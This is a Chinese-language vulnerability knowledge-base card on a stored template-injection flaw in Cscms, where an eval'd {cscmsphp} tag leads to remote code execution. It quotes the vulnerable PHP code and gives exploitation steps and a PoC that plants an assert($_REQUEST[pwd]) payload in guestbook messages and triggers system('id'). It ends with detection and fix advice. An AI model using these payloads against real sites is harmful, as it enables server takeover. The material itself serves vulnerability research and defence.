---
id: web-generic-ssti-cscms-cscmsphp-template-tag-eval-gbook-stored-injection
title: Cscms 模板引擎 {cscmsphp} 标签 eval：template_parse 正则捕获标签内容后 eval("return ...")，gbook 留言经数据库拼回模板触发存储型 SSTI
type: scenario
domain: web
path: web/generic/ssti
technique: cscms-cscmsphp-template-tag-eval-ssti
tags:
- php
- cscms
- cms
- ssti
- template-injection
- eval
- stored-rce
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T11:24:06+08:00'
  notes: 已对照原文核对（原文无图片）：cscms_php 的 eval(" return $content")、template_parse 的 {cscmsphp} 正则、Cstpl::gbook_list 从 v41_gbook 取留言 str_replace 回 $Mark_Text 再 template_parse(false)、/index.php/gbook/add 无过滤、gbook/lists/1?pwd=phpinfo() 与 dance/search?key= 两个 PoC 均与原文逐字一致；已把断链的 pbootcms 相关卡 wikilink 修正为 web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass；原文无受影响版本、无 CVE；skipped 复核：海洋CMS 段与 web-php-rce-seacms-search-template-code-execution、苹果CMS 段与 web-generic-ssti-maccms-ifex-template-tag-eval-injection 均同场景覆盖，DuomiCMS 只有一行 PoC 无分析与验证，跳过合理；无 sources、无赛事名、domain=web 与 path 第一段一致。
url: /docs/web/generic/ssti/web-generic-ssti-cscms-cscmsphp-template-tag-eval-gbook-stored-injection/
draft: false
kb_aliases:
- Cscms SSTI
- cscmsphp 标签
- Cscms 模板注入
- cscms_php eval
- Cscms gbook 留言 RCE
- Csskins template_parse
- Cscms 存储型 SSTI
---

## 一句话结论

Cscms 的模板解析 `Csskins::template_parse` 用正则 `/{cscmsphp}([\s\S]+?){\/cscmsphp}/` 捕获 `{cscmsphp}...{/cscmsphp}` 标签内容后，在 `cscms_php()` 里 `eval(" return $content")` 直接执行；而 `Cstpl::gbook_list` 会把数据库取出的留言内容经 `str_replace` 拼进待渲染模板 `$Mark_Text` 后再次调用 `template_parse`，于是向留言板提交 `{cscmsphp}assert($_REQUEST[pwd]);{/cscmsphp}`、再访问留言列表带 `pwd=phpinfo();` 即可在页面渲染时执行任意 PHP（存储型 SSTI → RCE）。

## 原理

- **eval 执行模板标签**：`upload/cscms/app/models/Csskins.php`：

  ```php
  public function cscms_php($php,$content,$str) {
      $evalstr=" return $content";
      $newsphp=eval($evalstr);
      $str=str_replace($php,$newsphp,$str);
      return $str;
  }
  ```

  `template_parse()` 中 `preg_match_all('/{cscmsphp}([\s\S]+?){\/cscmsphp}/',$str,$php_arr)` 对每个命中调用 `cscms_php($php_arr[0][$i], $php_arr[1][$i], $str)`——`$php_arr[1][$i]` 即标签内的源码被 `eval(" return $content")` 执行。
- **用户数据进入模板再解析**：全局搜 `template_parse` 调用者多为 `$Mark_Text=$this->Csskins->template_parse($Mark_Text,true);`。`Cstpl::gbook_list()` 从 `v41_gbook` 查留言，`cscms_skins(...)` 按行拼出 `$data_content`，再 `$Mark_Text=str_replace($page_arr[0][0],$data_content,$Mark_Text);` 把留言内容替换进模板占位块，末尾 `$Mark_Text=$this->Csskins->template_parse($Mark_Text,false);` 再次解析——留言文本里的 `{cscmsphp}` 标签就被 eval 掉。
- **留言入口无过滤**：留言提交到 `/index.php/gbook/add`（原文"在 add 的方法内，并没有什么过滤的方式"），内容落库即成为上述 `$data_content`。
- **另一入口**：`index.php/dance/search?key={cscmsphp}phpinfo();{/cscmsphp}` 直接把 search 的 `key` 参数拼进模板（原文另给该 PoC，但提示 dance 模块可能不可用）。
- **为什么成立**：自研模板引擎用"eval 自定义 PHP 标签"实现模板功能，而本应纯文本展示的留言（二次拼回模板）也走了同一解析——存储型 SSTI。

## 触发条件

- 目标为 Cscms（原文环境 PHP 5.6 + Apache + MySQL，upload/cscms 目录），存在 `{cscmsphp}` 标签解析与 `Csskins::template_parse`/`cscms_php`；
- 留言板 gbook 开放（`User_BookFun != 0`）且 `/index.php/gbook/add` 无过滤；
- 可访问留言列表 `/index.php/gbook/lists/1` 触发模板重渲染；
- 或存在把用户参数拼入模板再 template_parse 的其他入口（如 dance/search 的 key）。

## 利用步骤

1. 访问 `http://target/cscms/upload/index.php/gbook`，抓包找到留言提交 `/index.php/gbook/add`。
2. 留言内容填 `{cscmsphp}assert($_REQUEST[pwd]);{/cscmsphp}` 提交（无过滤入库）。
3. 访问 `http://target/cscms/upload/index.php/gbook/lists/1?pwd=phpinfo();` → 留言拼回模板，template_parse 执行 `assert($_REQUEST['pwd'])` → 回显 phpinfo。
4. 改 `pwd=system('id')` 等执行命令 / 写 webshell。
5. 备选入口：`index.php/dance/search?key={cscmsphp}phpinfo();{/cscmsphp}`。

## PoC

```text
# 入口 /index.php/gbook/add 提交留言（无过滤）
{cscmsphp}assert($_REQUEST[pwd]);{/cscmsphp}

# 触发：访问留言列表并传入要执行的 PHP 代码
GET /index.php/gbook/lists/1?pwd=phpinfo();
# 或
GET /index.php/gbook/lists/1?pwd=system('id');

# 第二入口（dance 模块可用时）
GET /index.php/dance/search?key={cscmsphp}phpinfo();{/cscmsphp}
```

## 变体与关联

- **同家族「CMS 模板标签 eval」SSTI**：[[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]（苹果 CMS `{if-...:...}` ifex → eval）、[[web-generic-ssti-maccms-wd-backtrack-waf-ifex-eval]]、[[web-php-rce-seacms-search-template-code-execution]]（海洋 CMS search 的 `{searchpage:...}` 参数拼表达式 → eval）、[[web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass]]、[[web-php-rce-pbootcms-message-iflabel-doublewrite-eval-checks-bypass]]。
- **Cscms 其它卡**：[[web-php-rce-cscms-plugins-setting-save-rewrite-file-write]]、[[web-generic-ssrf-cscms-admin-collect-cjurl-curl]]。
- 变体：标签内容只要求是 PHP 表达式（`return $content`）→ 落地 webshell/命令；存储型入口可换其它会入库再回显渲染的功能（评论/公告等）；`$_REQUEST` 的传参来源可换 POST/COOKIE。

## 检测与防御

- 检测：请求/留言内容中出现 `{cscmsphp}`、`{/cscmsphp}`、`{if`、`{searchpage:` 等模板标签；留言等文本字段含 PHP 语句；渲染后响应出现 phpinfo/命令输出。
- 修复：升级 Cscms 修复版本；模板标签解析改为白名单（不允许任意 PHP 代码）；移除把用户文本再次送入模板解析的做法；对留言等输入做 HTML 编码后只作文本输出。
- 加固：`disable_functions` 禁用 assert/system 等；Web 进程低权限；WAF 拦截 `{cscmsphp}` 等标签。
